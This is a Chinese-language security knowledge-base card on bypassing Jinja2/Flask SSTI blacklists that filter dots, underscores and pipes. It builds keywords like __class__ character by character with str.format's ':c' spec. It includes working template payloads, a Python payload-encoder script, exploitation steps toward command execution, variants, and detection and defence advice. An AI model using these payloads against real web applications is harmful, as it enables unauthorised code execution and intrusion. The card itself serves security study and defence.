---
id: web-python-ssti-jinja2-format-c-spec-char-construction-bypass
title: Jinja2 SSTI 点/下划线/管道符全被过滤：用 str.format 的 :c 格式符逐字符拼出 __class__ 等关键字
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-format-c-spec-char-construction-bypass
tags:
- python
- jinja2
- flask
- ssti
- waf-bypass
- blacklist
- format-string
- char-construction
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1198
  verified_at: '2026-12-14T00:05:48+08:00'
  notes: 已对照原文全文与全部4张图片核对：{0:c}["format"](95) 逐字符构造 __class__ 并在 Flask 靶机回显 class str、%c 变体回显、f-string 本地可执行但模板中因花括号冲突失败，均与卡一致；绕过阶梯（方括号取值/字符串拼接/|attr 外部参数）为原文前置知识。未验证点：后续 RCE 链原文未展开，PoC 未在本机复跑
url: /docs/web/python/ssti/web-python-ssti-jinja2-format-c-spec-char-construction-bypass/
draft: false
kb_aliases:
- '{0:c} 构造字符串'
- str.format 字符构造绕过 SSTI
- format 的 c 格式符
- 无下划线无点无管道 SSTI
- Flask 模板格式化字符绕过
- python 格式化字符串绕 WAF
---

## 一句话结论

当 Jinja2/Flask SSTI 过滤了点号、下划线和 `|`（`|attr` 不可用）时，可用 Python `str.format` 的 `:c` 格式符把 ASCII 码转成字符：模板里 `"{0:c}"["format"](95)` 得到 `_`，把一串这样的表达式用 `+`（URL 中 `%2b`）连接即可拼出 `__class__`、`__mro__`、`__subclasses__`、`__globals__` 等被过滤的关键字，再配合 `""[<拼出的字符串>]` 方括号取值完成对象遍历，绕过黑名单继续 SSTI 利用。

## 原理

- **`:c` 格式符**：Python 的 format 规范允许用 `c` 把整数格式化为对应 Unicode 字符，`'{0:c}'.format(98)` 即 `'b'`；模板中字符串字面量可以取下标/属性：`"{0:c}"["format"]` 拿到原生 `str.format` 方法，调用后逐字符生成任意字符串。整个 payload 不出现被过滤的下划线、点号，也不需要 `|` 过滤器。
- **绕过阶梯（原文前置知识）**：
  1. 点号被过滤：`""["__class__"]` 用方括号字符串取值替代 `"".__class__`；
  2. 关键字被过滤：`"__cla"+"ss__"` 用字符串拼接拆开敏感词；
  3. 下划线被过滤：`|attr(request['args']['x1'])` 把关键字放到外部请求参数，模板里不出现下划线；
  4. `|` 也被过滤：`|attr` 不可用，改用 `"{0:c}"["format"](95)` 现场生成下划线/字母，拼出关键字后再方括号取值。
- **为什么成立**：WAF 黑名单匹配的是模板源码文本，而 `__class__` 等字符串是渲染时由整数码点生成的，源码中只有 `{0:c}`、`format`、数字与 `+`；`format` 是合法属性名（不含下划线），`["format"]` 又避免点号。生成出的关键字作为 `__getitem__` 的键使用，等价于属性访问。
- **危害**：恢复被黑名单切断的属性遍历能力，继续按标准链 `__class__ → __mro__ → __subclasses__() → __init__.__globals__ → __builtins__` 走到命令执行/文件读取。

## 触发条件

- 用户输入被作为 Jinja2 模板源码渲染（SSTI），且回显可见（或存在布尔/时间 oracle）。
- WAF 过滤点号、下划线、`|` 等字符，但未过滤单/双引号、花括号、`+`、`format` 关键字与数字（原文靶机环境）。
- 模板中字符串字面量的属性/下标访问未被沙箱完全禁用（非严格 SandboxedEnvironment，或沙箱允许 `format`）。

## 利用步骤

1. 探测过滤：确认 `.`、`_`、`|` 被拦，`{{7*7}}` 可求值，引号与 `+` 可用。
2. 验证字符生成：`{{"{0:c}"["format"](95)}}` 应回显 `_`。
3. 用脚本把目标关键字（如 `__class__`）逐字符转成 `'{0:c}'['format'](<ord>)` 并用 `+` 连接，URL 编码时把 `+` 写成 `%2b`。
4. 构造访问：`{{""["<拼出的 __class__>"]}}` 回显 `<class 'str'>`，确认方括号取值可用。
5. 按标准 SSTI 链继续：拼出 `__mro__`、`__subclasses__`、`__init__`、`__globals__`、`__builtins__`、`__import__`、`popen`/`eval` 等关键字，逐步取值并调用命令。
6. 备选格式符：`%` 格式化 `"%c" % (98)` 同样可生成字符（原文另一张截图验证可用）；f-string 因 `{}` 与模板定界符冲突在 Flask 中不可用（原文实测失败）。

## PoC

```jinja2
{# 生成 "_" #}
{{"{0:c}"["format"](95)}}

{# 拼出 __class__（+ 在 URL 中编码为 %2b），再用方括号取属性 #}
{{""['{0:c}'['format'](95)%2b'{0:c}'['format'](95)%2b'{0:c}'['format'](99)%2b'{0:c}'['format'](108)%2b'{0:c}'['format'](97)%2b'{0:c}'['format'](115)%2b'{0:c}'['format'](115)%2b'{0:c}'['format'](95)%2b'{0:c}'['format'](95)]}}
```

```python
# 编码脚本（把任意关键字转成 format 表达式，+ 编码为 %2b）
def product(poc):
    payload = ''
    for ch in poc:
        payload += "'{0:c}'['format'](%d)+" % ord(ch)
    return payload[:-1]

print(product('__class__').replace('+', '%2b'))
```

说明：原文在 Flask 靶机上用上述 payload 回显 `Hello <class 'str'>`，确认字符串构造与方括号取值成立；后续到命令执行的步骤原文未展开（称"机械化操作"），属标准 SSTI 链。未在本机复跑，仅限授权测试。

## 变体与关联

- 变体：`%c` 百分号格式化 `"%c" % (98)` 可替代 `:c` 格式符（原文截图验证）；也可用 `chr()`、`dict(c=x)|join`、`lipsum|urlencode|first` 等生成字符，取决于哪些字符/过滤器可用。
- 变体：关键字拼接可用相邻字符串字面量（Jinja 会把相邻字面量拼接）或 `~` 连接，减少 `+` 特征。
- 关联：既有 `%c` 元组格式化绕过卡（黑名单下用过滤器拼出 `%c` 与数字）；`chr` 逐字符构造卡；`dict|join` 拼关键字卡；`|attr` 无点号访问卡与 CVE-2025-27516 沙箱 `format` 逃逸卡（后者利用沙箱检查缺口，与本卡的 WAF 字符黑名单绕过目标不同）。
- 边界：严格 `SandboxedEnvironment` 会拦截 `__class__`/`__globals__` 等属性与 `format`，本技巧只解决源码层黑名单，不解决沙箱；引号被过滤时需先用其他方式生成引号字符；payload 长度随关键字增长急剧膨胀，可能触发长度限制。

## 检测与防御

- 检测：模板输入中出现 `{0:c}`/`{N:c}`、`["format"]`、大量 `+` 连接的格式化表达式、`%c` 元组重复等"整数码点生成字符"特征；同一参数长度异常且含大量括号/数字。
- 防御：不要渲染用户可控模板源码；启用 Jinja2 SandboxedEnvironment 白名单并禁用 `format` 等危险属性；WAF 从正则黑名单升级为语法级检测（识别格式化字符生成、方括号取值组合）；限制模板表达式长度。
